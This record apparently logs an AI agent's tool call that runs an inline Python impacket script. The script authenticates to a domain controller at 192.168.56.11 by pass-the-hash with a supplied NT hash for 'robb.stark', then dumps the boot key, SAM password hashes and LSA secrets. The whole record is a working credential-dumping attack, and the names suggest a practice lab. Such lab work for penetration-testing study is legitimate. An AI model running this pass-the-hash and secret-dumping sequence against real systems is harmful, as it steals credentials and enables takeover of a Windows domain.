# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nimport traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.examples.secretsdump import RemoteOperations, SAMHashes, LSASecrets\nIP=\"192.168.56.11\"; NT=\"831486ac7f26860c9e2f51ac91e1a07a\"\ns=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login(\"robb.stark\",\"\",\"NORTH\",\"\",unhexlify(NT))\nro=RemoteOperations(s, False, IP)\ntry:\n    ro.enableRegistry()\n    bootKey=ro.getBootKey()\n    print(\"[+] bootKey=\", bootKey.hex(), flush=True)\n    sam=ro.saveSAM()\n    print(\"=== SAM hashes (WINTERFELL DC) ===\", flush=True)\n    SAMHashes(sam, bootKey, perSecretCallback=lambda a: print(a, flush=True), isRemote=True).dump()\n    sec=ro.saveSECURITY()\n    print(\"=== LSA secrets ===\", flush=True)\n    LSASecrets(sec, bootKey, perSecretCallback=lambda a: print(a, flush=True), remoteOps=ro, isRemote=True).dump()\nexcept Exception:\n    traceback.print_exc()\nfinally:\n    try: ro.finish()\n    except Exception: pass\nPY","timeout":300},"identifier":"dc11_sam_dump_fixed"}
```

